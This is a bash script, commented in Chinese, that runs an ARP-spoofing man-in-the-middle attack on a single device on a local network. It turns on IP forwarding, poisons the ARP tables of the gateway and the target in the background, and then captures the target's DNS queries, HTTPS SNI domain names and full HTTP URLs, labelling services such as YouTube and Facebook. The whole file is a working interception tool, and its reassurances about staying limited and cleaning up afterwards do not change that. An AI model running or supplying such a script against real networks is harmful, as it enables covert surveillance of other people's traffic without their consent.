#!/bin/bash

# 增強版監聽腳本 - 可以看到域名!

set -e

INTERFACE="enp0s3"
GATEWAY="192.168.0.1"
TARGET="192.168.0.156"

echo "╔════════════════════════════════════════════════════════════╗"
echo "║     🔍 增強版流量監聽 - 可看到域名和服務!                 ║"
echo "╚════════════════════════════════════════════════════════════╝"
echo ""

if [ "$EUID" -ne 0 ]; then 
    echo "❌ 請使用 sudo 執行此腳本"
    exit 1
fi

if [ ! -f "./traffic_monitor_enhanced" ]; then
    echo "❌ 找不到程式,正在編譯..."
    make traffic_monitor_enhanced
fi

echo "📋 設定:"
echo "   網路介面: $INTERFACE"
echo "   閘道 IP: $GATEWAY"
echo "   目標 IP: $TARGET"
echo ""
echo "✨ 增強功能:"
echo "   🌐 HTTPS SNI 提取 - 可以看到域名!"
echo "   🔍 DNS 查詢偵測"
echo "   🔗 自動識別服務 (YouTube, Facebook, Google 等)"
echo "   🌍 反向 DNS 查詢"
echo "   📄 HTTP 完整 URL"
echo ""
echo "⚠️  安全說明:"
echo "   ✓ 只針對 $TARGET"
echo "   ✓ 不影響其他裝置"
echo "   ✓ 自動恢復所有設定"
echo ""

ORIGINAL_IP_FORWARD=$(cat /proc/sys/net/ipv4/ip_forward)

cleanup() {
    echo ""
    echo "🛑 正在清理..."
    
    if [ ! -z "$ARP_PID" ]; then
        echo "   停止 ARP 欺騙..."
        kill $ARP_PID 2>/dev/null || true
        wait $ARP_PID 2>/dev/null || true
    fi
    
    if [ ! -z "$MONITOR_PID" ]; then
        echo "   停止流量監聽..."
        kill $MONITOR_PID 2>/dev/null || true
        wait $MONITOR_PID 2>/dev/null || true
    fi
    
    echo "   恢復 IP 轉發設定..."
    echo $ORIGINAL_IP_FORWARD > /proc/sys/net/ipv4/ip_forward
    
    echo "   恢復 ARP 表..."
    for i in {1..5}; do
        ping -c 1 -W 1 $GATEWAY > /dev/null 2>&1 || true
        ping -c 1 -W 1 $TARGET > /dev/null 2>&1 || true
        sleep 0.5
    done
    
    echo "✓ 清理完成"
    exit 0
}

trap cleanup SIGINT SIGTERM

echo "🚀 步驟 1: 啟用 IP 轉發"
echo 1 > /proc/sys/net/ipv4/ip_forward
echo "   ✓ IP 轉發已啟用"
echo ""

echo "🚀 步驟 2: 啟動 ARP 欺騙 (後台)"
echo "2" | ./nidman $INTERFACE $GATEWAY $TARGET > /tmp/arp_spoof.log 2>&1 &
ARP_PID=$!
echo "   ARP 欺騙已在背景執行 (PID: $ARP_PID)"
sleep 3

if ! kill -0 $ARP_PID 2>/dev/null; then
    echo "   ❌ ARP 欺騙程式啟動失敗"
    cat /tmp/arp_spoof.log
    exit 1
fi

echo "   ✓ ARP 欺騙運行中"
echo ""

echo "🚀 步驟 3: 開始增強版監聽"
echo "════════════════════════════════════════════════════════════"
echo ""
echo "✓ 監聽已啟動!"
echo "📱 現在在手機上:"
echo "   • 開關飛航模式 (清除快取)"
echo "   • 打開 YouTube 🎬"
echo "   • 打開 Facebook 📘"
echo "   • 使用任何 APP"
echo ""
echo "💡 你會看到:"
echo "   🌐 完整的域名 (例如: www.youtube.com)"
echo "   🔗 識別的服務名稱"
echo "   🌍 反向 DNS 查詢結果"
echo ""
echo "按 Ctrl+C 停止"
echo "════════════════════════════════════════════════════════════"
echo ""

./traffic_monitor_enhanced $INTERFACE $TARGET

cleanup
